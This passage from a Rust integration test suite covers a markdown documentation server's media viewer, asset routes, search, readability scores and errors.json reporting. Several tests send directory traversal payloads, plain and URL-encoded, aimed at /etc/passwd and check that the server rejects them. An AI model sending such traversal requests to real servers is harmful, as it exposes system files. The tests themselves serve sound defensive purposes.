    std::fs::create_dir_all(repo.path().join("docs")).unwrap();
    std::fs::copy(&test_pdf_src, &pdf_path).unwrap();

    // Create a fake sidecar file (valid but small JPEG)
    let sidecar_path = repo.path().join("docs/test.pdf.cover.jpg");
    // Create a minimal valid JPEG (just magic bytes + minimal structure)
    let stale_jpg: Vec<u8> = vec![
        0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, // JPEG SOI + APP0
        0x49, 0x46, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, // JFIF header
        0x00, 0x01, 0x00, 0x00, 0xFF, 0xD9, // EOI
    ];
    std::fs::write(&sidecar_path, &stale_jpg).unwrap();

    // Make the sidecar older than the PDF (stale)
    let old_time = std::time::SystemTime::UNIX_EPOCH + std::time::Duration::from_secs(1000000000);
    set_mtime(&sidecar_path, old_time);

    // Now touch the PDF to make it newer than the sidecar
    let now = std::time::SystemTime::now();
    set_mtime(&pdf_path, now);

    let server = TestServer::start(&repo).await;
    let response = server.get("/docs/test.pdf.cover.jpg").await;

    // Should serve successfully (either regenerated or stale fallback)
    assert_eq!(response.status(), 200);
    assert_eq!(
        response.headers().get("content-type").unwrap(),
        "image/jpeg"
    );

    let body = response.bytes().await.unwrap();
    // If pdfium is not available, we fall back to stale sidecar
    // If pdfium is available, we regenerate (larger file)
    // Either way, we should get valid JPEG data
    assert!(
        body.len() >= stale_jpg.len(),
        "Should serve at least the stale sidecar"
    );
    assert_eq!(
        &body[0..2],
        &[0xFF, 0xD8],
        "Should be valid JPEG (SOI marker)"
    );
}

/// Test that PDF cover requests without sidecar return 404 when pdfium is not available.
///
/// Note: This test verifies the graceful failure case. In production with pdfium
/// available, dynamic generation would succeed.
#[cfg(feature = "media-metadata")]
#[tokio::test]
async fn test_pdf_cover_no_sidecar_returns_404_without_pdfium() {
    let repo = TestRepo::new();

    // Copy a real PDF to the test repo (no sidecar)
    let test_pdf_src = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/pdfs/DGA.pdf");
    let pdf_path = repo.path().join("docs/report.pdf");
    std::fs::create_dir_all(repo.path().join("docs")).unwrap();
    std::fs::copy(&test_pdf_src, &pdf_path).unwrap();

    // No sidecar file exists
    let sidecar_path = repo.path().join("docs/report.pdf.cover.jpg");
    assert!(!sidecar_path.exists());

    let server = TestServer::start(&repo).await;
    let response = server.get("/docs/report.pdf.cover.jpg").await;

    // Without pdfium, this will return 404 (no sidecar, can't generate)
    // With pdfium available, this would return 200 with generated cover
    // We accept either outcome as valid for this test
    let status = response.status();
    assert!(
        status == 200 || status == 404,
        "Expected 200 (pdfium available) or 404 (pdfium unavailable), got {}",
        status
    );
}

// ============================================================================
// Media Viewer Tests
// ============================================================================

#[tokio::test]
async fn test_media_viewer_video_missing_path_returns_error() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Request video viewer without path parameter should return 400 Bad Request
    let response = server.get("/.mbr/videos/").await;

    assert_eq!(
        response.status(),
        400,
        "Missing path parameter should return 400 Bad Request"
    );

    let html = response.text().await.unwrap();
    assert!(
        html.contains("Bad Request") || html.contains("Missing"),
        "Error page should indicate missing path. Got: {}",
        &html[..std::cmp::min(500, html.len())]
    );
}

#[tokio::test]
async fn test_media_viewer_video_valid_path_returns_200() {
    let repo = TestRepo::new();

    // Create a test video file
    repo.create_dir("videos");
    repo.create_static_file("videos/test.mp4", b"fake video content");

    let server = TestServer::start(&repo).await;

    // Request video viewer with valid path
    let response = server.get("/.mbr/videos/?path=/videos/test.mp4").await;

    assert_eq!(
        response.status(),
        200,
        "Valid video path should return 200 OK"
    );

    let html = response.text().await.unwrap();

    // Verify the media viewer template is rendered
    assert!(
        html.contains("mbr-media-viewer"),
        "Response should contain mbr-media-viewer component. Got: {}",
        &html[..std::cmp::min(1000, html.len())]
    );

    // Verify media type is set correctly
    assert!(
        html.contains("video") || html.contains("Video"),
        "Response should indicate video media type"
    );
}

#[tokio::test]
async fn test_media_viewer_video_directory_traversal_blocked() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Attempt directory traversal via path parameter
    let response = server.get("/.mbr/videos/?path=/../etc/passwd").await;

    assert_eq!(
        response.status(),
        403,
        "Directory traversal should return 403 Forbidden"
    );

    let html = response.text().await.unwrap();
    assert!(
        html.contains("Forbidden") || html.contains("Access denied"),
        "Error page should indicate access denied. Got: {}",
        &html[..std::cmp::min(500, html.len())]
    );
}

#[tokio::test]
async fn test_media_viewer_video_url_encoded_traversal_blocked() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // URL-encoded ".." = "%2e%2e"
    let response = server
        .get("/.mbr/videos/?path=%2f%2e%2e%2fetc%2fpasswd")
        .await;

    assert_eq!(
        response.status(),
        403,
        "URL-encoded directory traversal should return 403 Forbidden"
    );
}

#[tokio::test]
async fn test_media_viewer_video_nonexistent_file_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Request a video file that doesn't exist
    let response = server
        .get("/.mbr/videos/?path=/videos/nonexistent.mp4")
        .await;

    assert_eq!(
        response.status(),
        404,
        "Nonexistent video file should return 404 Not Found"
    );
}

#[tokio::test]
async fn test_media_viewer_video_nested_path() {
    let repo = TestRepo::new();

    // Create a nested video structure
    repo.create_dir("videos/2024/january");
    repo.create_static_file("videos/2024/january/event.mp4", b"fake video");

    let server = TestServer::start(&repo).await;

    let response = server
        .get("/.mbr/videos/?path=/videos/2024/january/event.mp4")
        .await;

    assert_eq!(
        response.status(),
        200,
        "Nested video path should return 200 OK"
    );

    let html = response.text().await.unwrap();
    assert!(
        html.contains("mbr-media-viewer"),
        "Response should contain media viewer component"
    );
}

#[tokio::test]
async fn test_media_viewer_video_with_spaces_in_path() {
    let repo = TestRepo::new();

    // Create a video file with spaces in the name
    repo.create_dir("videos");
    repo.create_static_file("videos/my video file.mp4", b"fake video");

    let server = TestServer::start(&repo).await;

    // URL-encoded path with spaces
    let response = server
        .get("/.mbr/videos/?path=/videos/my%20video%20file.mp4")
        .await;

    assert_eq!(
        response.status(),
        200,
        "Video path with spaces should return 200 OK"
    );
}

#[tokio::test]
async fn test_media_viewer_pdf_missing_path_returns_error() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Request PDF viewer without path parameter
    let response = server.get("/.mbr/pdfs/").await;

    assert_eq!(
        response.status(),
        400,
        "Missing path parameter should return 400 Bad Request"
    );
}

#[tokio::test]
async fn test_media_viewer_pdf_valid_path_returns_200() {
    let repo = TestRepo::new();

    // Create a test PDF file
    repo.create_dir("documents");
    repo.create_static_file("documents/report.pdf", b"%PDF-1.4 fake pdf");

    let server = TestServer::start(&repo).await;

    let response = server.get("/.mbr/pdfs/?path=/documents/report.pdf").await;

    assert_eq!(
        response.status(),
        200,
        "Valid PDF path should return 200 OK"
    );

    let html = response.text().await.unwrap();
    assert!(
        html.contains("mbr-media-viewer"),
        "Response should contain mbr-media-viewer component"
    );
}

#[tokio::test]
async fn test_media_viewer_audio_missing_path_returns_error() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Request audio viewer without path parameter
    let response = server.get("/.mbr/audio/").await;

    assert_eq!(
        response.status(),
        400,
        "Missing path parameter should return 400 Bad Request"
    );
}

#[tokio::test]
async fn test_media_viewer_audio_valid_path_returns_200() {
    let repo = TestRepo::new();

    // Create a test audio file
    repo.create_dir("audio");
    repo.create_static_file("audio/song.mp3", b"fake mp3 content");

    let server = TestServer::start(&repo).await;

    let response = server.get("/.mbr/audio/?path=/audio/song.mp3").await;

    assert_eq!(
        response.status(),
        200,
        "Valid audio path should return 200 OK"
    );

    let html = response.text().await.unwrap();
    assert!(
        html.contains("mbr-media-viewer"),
        "Response should contain mbr-media-viewer component"
    );
}

#[tokio::test]
async fn test_media_viewer_has_breadcrumbs() {
    let repo = TestRepo::new();

    repo.create_dir("videos/tutorials");
    repo.create_static_file("videos/tutorials/lesson.mp4", b"fake video");

    let server = TestServer::start(&repo).await;

    let response = server
        .get("/.mbr/videos/?path=/videos/tutorials/lesson.mp4")
        .await;

    assert_eq!(response.status(), 200);

    let html = response.text().await.unwrap();

    // Check for breadcrumb navigation
    assert!(
        html.contains("tutorials") || html.contains("videos"),
        "Response should contain breadcrumb navigation"
    );
}

#[tokio::test]
async fn test_media_viewer_has_back_navigation() {
    let repo = TestRepo::new();

    repo.create_dir("videos");
    repo.create_static_file("videos/demo.mp4", b"fake video");

    let server = TestServer::start(&repo).await;

    let response = server.get("/.mbr/videos/?path=/videos/demo.mp4").await;

    assert_eq!(response.status(), 200);

    let html = response.text().await.unwrap();

    // Check for back navigation
    assert!(
        html.contains("Back") || html.contains("parent_path") || html.contains("/videos/"),
        "Response should contain back navigation"
    );
}

// ==================== MBR Assets Path Traversal Tests ====================
//
// Note: Axum normalizes URL paths BEFORE route matching, providing first-layer defense.
// For example, `/.mbr/../readme.md` becomes `/readme.md` at the framework level.
// Our `safe_join_asset` function provides defense-in-depth for edge cases.
// These tests verify the combined security behavior.

#[tokio::test]
async fn test_mbr_assets_traversal_normalized_by_framework() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Axum normalizes `/.mbr/../readme.md` to `/readme.md` before routing
    // This means the request never reaches serve_mbr_assets at all
    // Instead it routes to the markdown handler and returns 200 for readme.md
    // This is framework-level security - the traversal is neutralized
    let response = server.get("/.mbr/../readme.md").await;
    // The normalized path /readme.md routes to markdown handler
    assert!(
        response.status() == 200 || response.status() == 301,
        "Framework normalizes path - should route to markdown handler"
    );
}

#[tokio::test]
async fn test_mbr_assets_nonexistent_file_returns_404() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    let server = TestServer::start(&repo).await;

    // Request for nonexistent .mbr file should return 404
    let response = server.get("/.mbr/nonexistent.css").await;
    assert_eq!(
        response.status(),
        404,
        "Nonexistent .mbr file should return 404"
    );
}

#[tokio::test]
async fn test_mbr_assets_cannot_access_files_outside_mbr_dir() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");
    repo.create_markdown("secret.md", "# Secret content");
    repo.create_dir(".mbr");
    repo.create_static_file(".mbr/user.css", b"body {}");

    let server = TestServer::start(&repo).await;

    // Even if somehow a path like "/../secret.md" reached serve_mbr_assets,
    // safe_join_asset would reject it. We can't easily test this at integration
    // level due to Axum's normalization, but the unit tests in server.rs verify it.
    // Here we verify that .mbr serves only .mbr content.
    let response = server.get("/.mbr/user.css").await;
    assert_eq!(response.status(), 200, ".mbr file should be accessible");

    // A file that exists at root but not in .mbr should not be found via /.mbr/
    let response = server.get("/.mbr/secret.md").await;
    assert_eq!(
        response.status(),
        404,
        "Files outside .mbr dir should not be accessible via /.mbr/ route"
    );
}

#[tokio::test]
async fn test_mbr_assets_valid_file_still_works() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    // Create a custom CSS file in .mbr directory
    repo.create_dir(".mbr");
    repo.create_static_file(".mbr/user.css", b"body { color: red; }");

    let server = TestServer::start(&repo).await;

    // Valid .mbr asset request should still work
    let response = server.get("/.mbr/user.css").await;
    assert_eq!(
        response.status(),
        200,
        "Valid .mbr asset should return 200 OK"
    );

    let content = response.text().await.unwrap();
    assert!(
        content.contains("body { color: red; }"),
        "Should return the correct CSS content"
    );
}

#[tokio::test]
async fn test_mbr_assets_nested_path_works() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Hello");

    // Create nested directory structure in .mbr
    repo.create_dir(".mbr/custom/styles");
    repo.create_static_file(
        ".mbr/custom/styles/theme.css",
        b".theme { display: block; }",
    );

    let server = TestServer::start(&repo).await;

    // Nested path should work
    let response = server.get("/.mbr/custom/styles/theme.css").await;
    assert_eq!(
        response.status(),
        200,
        "Nested .mbr asset path should return 200 OK"
    );
}

#[tokio::test]
async fn test_code_blocks_with_unsupported_language_render_correctly() {
    let repo = TestRepo::new();
    let markdown = concat!(
        "# Code Examples\n\n",
        "```rust\nfn hello() { println!(\"hi\"); }\n```\n\n",
        "```totally_bogus_lang\nsome code here\n```\n\n",
        "```python\ndef hello(): pass\n```",
    );
    repo.create_markdown("code.md", markdown);

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/code/").await;

    // Page renders successfully with all code blocks
    assert_html_contains(&html, "Code Examples");
    assert_html_contains(&html, "language-rust");
    assert_html_contains(&html, "language-totally_bogus_lang");
    assert_html_contains(&html, "language-python");

    // Code content is preserved
    assert_html_contains(&html, "fn hello");
    assert_html_contains(&html, "some code here");
    assert_html_contains(&html, "def hello");

    // hljs component is present so client-side highlighting can proceed
    assert_html_contains(&html, "mbr-hljs");
}

// ==================== Title Prefix/Suffix Tests ====================

#[tokio::test]
async fn test_title_prefix_in_markdown_page() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "readme.md",
        "---\ntitle: My Page\n---\n\n# My Page\n\nContent.",
    );

    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.title_prefix = "My Site: ".to_string();
    })
    .await;

    let html = server.get_text("/readme/").await;
    assert_html_contains(&html, "<title>My Site: My Page</title>");
}

#[tokio::test]
async fn test_title_suffix_in_markdown_page() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "readme.md",
        "---\ntitle: My Page\n---\n\n# My Page\n\nContent.",
    );

    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.title_suffix = " | My Site".to_string();
    })
    .await;

    let html = server.get_text("/readme/").await;
    assert_html_contains(&html, "<title>My Page | My Site</title>");
}

#[tokio::test]
async fn test_title_prefix_and_suffix_combined() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "readme.md",
        "---\ntitle: My Page\n---\n\n# My Page\n\nContent.",
    );

    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.title_prefix = "PREFIX ".to_string();
        config.title_suffix = " SUFFIX".to_string();
    })
    .await;

    let html = server.get_text("/readme/").await;
    assert_html_contains(&html, "<title>PREFIX My Page SUFFIX</title>");
}

#[tokio::test]
async fn test_title_prefix_in_directory_listing() {
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/guide.md", "# Guide");

    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.title_prefix = "MySite: ".to_string();
    })
    .await;

    // Wait for scan so directory listing has files
    server.wait_for_scan().await;

    let html = server.get_text("/docs/").await;
    assert_html_contains(&html, "<title>MySite: ");
}

// ==================== Tag Page Search Tests ====================

#[tokio::test]
async fn test_search_finds_tag_pages() {
    let repo = TestRepo::new();
    // Create files with tags
    repo.create_markdown(
        "guide.md",
        "---\ntitle: Rust Guide\ntags:\n  - rust\n  - programming\n---\n\nContent.",
    );
    repo.create_markdown(
        "tutorial.md",
        "---\ntitle: Rust Tutorial\ntags:\n  - rust\n---\n\nMore content.",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Search for "rust" in metadata scope — should find the tag page too
    let response = server
        .post_json("/.mbr/search", r#"{"q": "rust", "scope": "metadata"}"#)
        .await;
    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();
    let results = body["results"].as_array().unwrap();

    // Should find the tag page /tags/rust/
    let tag_result = results
        .iter()
        .find(|r| r["filetype"].as_str().unwrap() == "tag");
    assert!(
        tag_result.is_some(),
        "Expected to find a tag page result: {:?}",
        results
    );

    let tag_result = tag_result.unwrap();
    assert_eq!(tag_result["url_path"].as_str().unwrap(), "/tags/rust/");
    assert!(
        tag_result["title"].as_str().unwrap().contains("rust"),
        "Tag page title should contain the tag name"
    );
    assert!(
        tag_result["description"]
            .as_str()
            .unwrap()
            .contains("2 pages"),
        "Tag page should show page count"
    );
}

#[tokio::test]
async fn test_search_tag_pages_with_custom_source() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "show1.md",
        "---\ntitle: Magic Show\nperformer: Joshua Jay\n---\n\nContent.",
    );
    repo.create_markdown(
        "show2.md",
        "---\ntitle: Card Tricks\nperformer: Joshua Jay\n---\n\nContent.",
    );

    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.tag_sources = vec![mbr::config::TagSource {
            field: "performer".to_string(),
            label: Some("Performer".to_string()),
            label_plural: Some("Performers".to_string()),
        }];
    })
    .await;
    server.wait_for_scan().await;

    let response = server
        .post_json("/.mbr/search", r#"{"q": "Joshua", "scope": "metadata"}"#)
        .await;
    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();
    let results = body["results"].as_array().unwrap();

    let tag_result = results
        .iter()
        .find(|r| r["filetype"].as_str().unwrap() == "tag");
    assert!(
        tag_result.is_some(),
        "Expected to find a performer tag page result: {:?}",
        results
    );

    let tag_result = tag_result.unwrap();
    assert!(
        tag_result["url_path"]
            .as_str()
            .unwrap()
            .contains("/performer/joshua_jay/"),
        "Tag page URL should use normalized value"
    );
    assert!(
        tag_result["title"].as_str().unwrap().contains("Performer"),
        "Tag page title should contain the source label"
    );
}

#[tokio::test]
async fn test_search_tag_pages_skipped_for_folder_scope() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "docs/guide.md",
        "---\ntitle: Guide\ntags:\n  - rust\n---\n\nContent.",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // Search with folder scope — tag pages should not appear
    let response = server
        .post_json(
            "/.mbr/search",
            r#"{"q": "rust", "scope": "metadata", "folder": "/docs/", "folder_scope": "current"}"#,
        )
        .await;
    assert_eq!(response.status(), 200);

    let body: serde_json::Value = response.json().await.unwrap();
    let results = body["results"].as_array().unwrap();

    let tag_result = results
        .iter()
        .find(|r| r["filetype"].as_str().unwrap() == "tag");
    assert!(
        tag_result.is_none(),
        "Tag pages should not appear when folder scope is current: {:?}",
        results
    );
}

// ============================================================================
// Readability Scores (window.extendedMeta)
// ============================================================================

#[tokio::test]
async fn test_readability_scores_injected_into_extended_meta() {
    let repo = TestRepo::new();
    // A document with enough sentences/words to produce plausible scores.
    repo.create_markdown(
        "article.md",
        "# Article\n\nThis is a simple test. It has several short sentences. \
         The quick brown fox jumps over the lazy dog. Another sentence follows.\n",
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/article/").await;

    // The extendedMeta literal should include both new fields as JS numbers
    // (not the string "null") because the document has words and sentences.
    assert!(
        html.contains("\"fleschReadingEase\":"),
        "expected fleschReadingEase field in extendedMeta; html snippet: {}",
        &html[..html.len().min(2000)]
    );
    assert!(
        html.contains("\"fleschKincaidGrade\":"),
        "expected fleschKincaidGrade field in extendedMeta"
    );
    // Sanity: we should NOT be rendering these as null for a non-trivial doc.
    assert!(
        !html.contains("\"fleschReadingEase\": null"),
        "FRE should be a number for a document with prose"
    );
    assert!(
        !html.contains("\"fleschKincaidGrade\": null"),
        "FKGL should be a number for a document with prose"
    );
}

#[tokio::test]
async fn test_readability_scores_null_for_code_only_document() {
    let repo = TestRepo::new();
    // A document with only a code block has zero words counted, so scores
    // should serialize as `null` and the template must render them literally.
    repo.create_markdown(
        "code-only.md",
        "```rust\nfn main() { println!(\"hello\"); }\n```\n",
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/code-only/").await;

    assert!(
        html.contains("\"fleschReadingEase\": null"),
        "FRE should be null for a code-only document"
    );
    assert!(
        html.contains("\"fleschKincaidGrade\": null"),
        "FKGL should be null for a code-only document"
    );
}

// ============================================================================
// Per-page errors.json endpoint
// ============================================================================

#[tokio::test]
async fn test_errors_json_clean_page_returns_empty() {
    let repo = TestRepo::new();
    repo.create_markdown("clean.md", "# Clean\n\nNo problems here.");

    let server = TestServer::start(&repo).await;
    let response = server.get("/clean/errors.json").await;

    assert_eq!(response.status(), 200);
    let json: serde_json::Value = response.json().await.unwrap();
    assert_eq!(json["page_url"], "/clean/");
    assert!(json["errors"].as_array().unwrap().is_empty());
}

#[tokio::test]
async fn test_errors_json_reports_broken_internal_link() {
    let repo = TestRepo::new();
    repo.create_markdown("page.md", "# Page\n\n[bad](/nonexistent/) link here.");

    let server = TestServer::start(&repo).await;
    let response = server.get("/page/errors.json").await;

    assert_eq!(response.status(), 200);
    let json: serde_json::Value = response.json().await.unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        errors.iter().any(|e| e["type"] == "broken_internal_link"
            && e["target"].as_str().unwrap().contains("/nonexistent")),
        "expected broken_internal_link in {:?}",
        errors
    );
}

#[tokio::test]
async fn test_errors_json_reports_broken_media_reference() {
    let repo = TestRepo::new();
    repo.create_markdown("media.md", "# Media\n\n![alt](./missing.png)");

    let server = TestServer::start(&repo).await;
    let response = server.get("/media/errors.json").await;

    assert_eq!(response.status(), 200);
    let json: serde_json::Value = response.json().await.unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        errors.iter().any(|e| e["type"] == "broken_media_reference"
            && e["kind"] == "image"
            && e["src"].as_str().unwrap().contains("missing.png")),
        "expected broken_media_reference image in {:?}",
        errors
    );
}

#[tokio::test]
async fn test_errors_json_reports_unresolved_wikilink() {
    let repo = TestRepo::new();
    // pulldown-cmark has native wikilink support when `ENABLE_WIKILINKS` is
    // on (we use `Options::all()` in `markdown.rs`), so simple `[[foo]]`
    // becomes `<a href="foo">foo</a>` and gets caught by the broken-internal-
    // link check instead. A literal `[[...]]` survives into HTML when it
    // appears inside a raw HTML block — this is the only pragmatic case
    // where the wikilink detector fires independently.
    repo.create_markdown(
        "wiki.md",
        "# Wiki\n\n<div class=\"raw\">See [[never-a-real-page]] here.</div>",
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/wiki/errors.json").await;

    assert_eq!(response.status(), 200);
    let json: serde_json::Value = response.json().await.unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        errors.iter().any(|e| e["type"] == "unresolved_wikilink"),
        "expected unresolved_wikilink in {:?}",
        errors
    );
}

#[tokio::test]
async fn test_errors_json_percent_encoded_link_to_existing_file_is_clean() {
    // Regression: axum percent-decodes live request paths before resolution,
    // so an authored href like /Target%20With%20Spaces/ must not be reported
    // as a broken internal link when "Target With Spaces.md" exists.
    let repo = TestRepo::new();
    repo.create_markdown("Target With Spaces.md", "# Target");
    repo.create_markdown(
        "page.md",
        "# Page\n\n[spaced](/Target%20With%20Spaces/) link here.",
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/page/errors.json").await;

    assert_eq!(response.status(), 200);
    let json: serde_json::Value = response.json().await.unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        errors.is_empty(),
        "percent-encoded link to existing file should produce no errors, got: {:?}",
        errors
    );
}

#[tokio::test]
async fn test_errors_json_returns_404_when_link_tracking_disabled() {
    let repo = TestRepo::new();
    repo.create_markdown("page.md", "# Page");

    let server = TestServer::start_with_config_fn(&repo, |cfg| {
        cfg.link_tracking = false;
    })
    .await;

    let response = server.get("/page/errors.json").await;
    assert_eq!(response.status(), 404);
}

#[tokio::test]
async fn test_errors_json_multiple_problem_types_on_one_page() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "mixed.md",
        concat!(
            "# Mixed\n\n",
            "[bad](./nonexistent/)\n\n",
            "![m](./missing.png)\n\n",
            // Inside a raw-HTML block, pulldown-cmark leaves `[[...]]`
            // untouched, exercising the unresolved-wikilink detector.
            "<div class=\"raw\">[[never-a-real-page]]</div>\n",
        ),
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/mixed/errors.json").await;

    assert_eq!(response.status(), 200);
    let json: serde_json::Value = response.json().await.unwrap();
    let errors = json["errors"].as_array().unwrap();

    assert!(errors.iter().any(|e| e["type"] == "broken_internal_link"));
    assert!(errors.iter().any(|e| e["type"] == "broken_media_reference"));
    assert!(errors.iter().any(|e| e["type"] == "unresolved_wikilink"));
}

#[tokio::test]
async fn test_errors_json_reports_unreadable_contact_fields() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "jane.md",
        "---\ntype: person\ntitle: Jane\nphones:\n  - {a: 1, b: 2}\n  - mobile: '555 0100'\naliases:\n  - [nested]\n---\nBody\n",
    );
    // The same shapes on a non-contact note are not contact problems.
    repo.create_markdown(
        "plain.md",
        "---\ntitle: Plain\nphones:\n  - {a: 1, b: 2}\n---\nBody\n",
    );

    let server = TestServer::start(&repo).await;
    let json: serde_json::Value = server.get("/jane/errors.json").await.json().await.unwrap();
    let fields: Vec<&str> = json["errors"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["type"] == "contact_data_problem")
        .filter_map(|e| e["field"].as_str())
        .collect();
    assert_eq!(fields, ["aliases", "phones"], "{json}");

    let plain: serde_json::Value = server.get("/plain/errors.json").await.json().await.unwrap();
    assert!(
        !plain["errors"]
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["type"] == "contact_data_problem"),
        "{plain}"
    );
}

#[tokio::test]
async fn test_errors_json_reports_frontmatter_parse_error() {
    let repo = TestRepo::new();
    // Invalid YAML frontmatter: `*` list markers with TAB indentation. This is
    // the real-world case (an Obsidian-style note) where the whole frontmatter
    // — including a valid `style: slides` — is silently discarded.
    repo.create_markdown(
        "broken.md",
        "---\ntitle: Broken\nstyle: slides\ntags:\n\t* presentation\n\t* ai\n---\n# Broken\n",
    );

    let server = TestServer::start(&repo).await;
    let response = server.get("/broken/errors.json").await;

    assert_eq!(response.status(), 200);
    let json: serde_json::Value = response.json().await.unwrap();
    let errors = json["errors"].as_array().unwrap();
    assert!(
        errors.iter().any(|e| e["type"] == "frontmatter_parse_error"
            && e["message"].as_str().is_some_and(|m| !m.is_empty())),
        "expected frontmatter_parse_error in {:?}",
        errors
    );
}

// ============================================================================
// errors.json: relationship data problems (cycles, ambiguous names)
// ============================================================================

/// Two notes each claiming the other as a parent. Impossible in a real family
/// tree, and the reason `family-chart`'s `d3.hierarchy()` allocated forever and
/// froze the browser on the affected person pages.
fn parent_child_cycle_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown(
        "people/ada.md",
        "---\ntype: person\nrelationships:\n  - type: parent\n    to: \"[[Bob]]\"\n---\n# Ada\n",
    );
    repo.create_markdown(
        "people/bob.md",
        "---\ntype: person\nrelationships:\n  - type: parent\n    to: \"[[Ada]]\"\n---\n# Bob\n",
    );
    // A third note outside the loop, to prove the report is scoped to members.
    repo.create_markdown("people/cleo.md", "---\ntype: person\n---\n# Cleo\n");
    repo
}

#[tokio::test]
async fn test_errors_json_reports_relationship_cycle() {
    let repo = parent_child_cycle_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let json: serde_json::Value = server
        .get("/people/ada/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let errors = json["errors"].as_array().unwrap();

    let cycle = errors
        .iter()
        .find(|e| e["type"] == "relationship_cycle")
        .unwrap_or_else(|| panic!("expected relationship_cycle in {errors:?}"));
    assert_eq!(cycle["rel_type"], "child");
    let members: Vec<&str> = cycle["members"]
        .as_array()
        .unwrap()
        .iter()
        .map(|m| m.as_str().unwrap())
        .collect();
    assert!(
        members.contains(&"/people/ada/") && members.contains(&"/people/bob/"),
        "both cycle members should be named: {members:?}"
    );
}

#[tokio::test]
async fn test_errors_json_cycle_is_reported_on_every_member_but_not_others() {
    let repo = parent_child_cycle_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    for page in ["/people/ada/", "/people/bob/"] {
        let json: serde_json::Value = server
            .get(&format!("{page}errors.json"))
            .await
            .json()
            .await
            .unwrap();
        assert!(
            json["errors"]
                .as_array()
                .unwrap()
                .iter()
                .any(|e| e["type"] == "relationship_cycle"),
            "{page} is a cycle member and must report it: {json:?}"
        );
    }

    // Cleo declares nothing and is in no cycle.
    let json: serde_json::Value = server
        .get("/people/cleo/errors.json")
        .await
        .json()
        .await
        .unwrap();
    assert!(
        !json["errors"]
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["type"] == "relationship_cycle"),
        "a note outside the cycle must not be flagged: {json:?}"
    );
}

#[tokio::test]
async fn test_errors_json_no_cycle_when_relationship_tracking_disabled() {
    let repo = parent_child_cycle_repo();
    let server = TestServer::start_with_config_fn(&repo, |cfg| {
        cfg.relationship_tracking = false;
    })
    .await;
    server.wait_for_scan().await;

    let json: serde_json::Value = server
        .get("/people/ada/errors.json")
        .await
        .json()
        .await
        .unwrap();
    assert!(
        !json["errors"]
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["type"] == "relationship_cycle"),
        "--no-relationship-tracking must report no relationship problems: {json:?}"
    );
}

#[tokio::test]
async fn test_errors_json_reports_ambiguous_relationship_endpoint() {
    // A John Doe Sr and a John Doe Jr: `to: "[[John Doe]]"` silently landed on
    // whichever sorted first, which is how a cycle gets closed by accident.
    let repo = TestRepo::new();
    repo.create_markdown(
        "people/john-jr.md",
        "---\ntype: person\ntitle: John Doe\n---\n# John Doe Jr\n",
    );
    repo.create_markdown(
        "people/john-sr.md",
        "---\ntype: person\ntitle: John Doe\n---\n# John Doe Sr\n",
    );
    repo.create_markdown(
        "people/zeb.md",
        "---\ntype: person\nrelationships:\n  - type: parent\n    to: \"[[John Doe]]\"\n---\n# Zeb\n",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let json: serde_json::Value = server
        .get("/people/zeb/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let errors = json["errors"].as_array().unwrap();

    let found = errors
        .iter()
        .find(|e| e["type"] == "ambiguous_relationship_endpoint")
        .unwrap_or_else(|| panic!("expected ambiguous_relationship_endpoint in {errors:?}"));
    assert_eq!(found["raw"], "[[John Doe]]");
    assert_eq!(found["resolved_to"], "/people/john-jr/");
    assert_eq!(
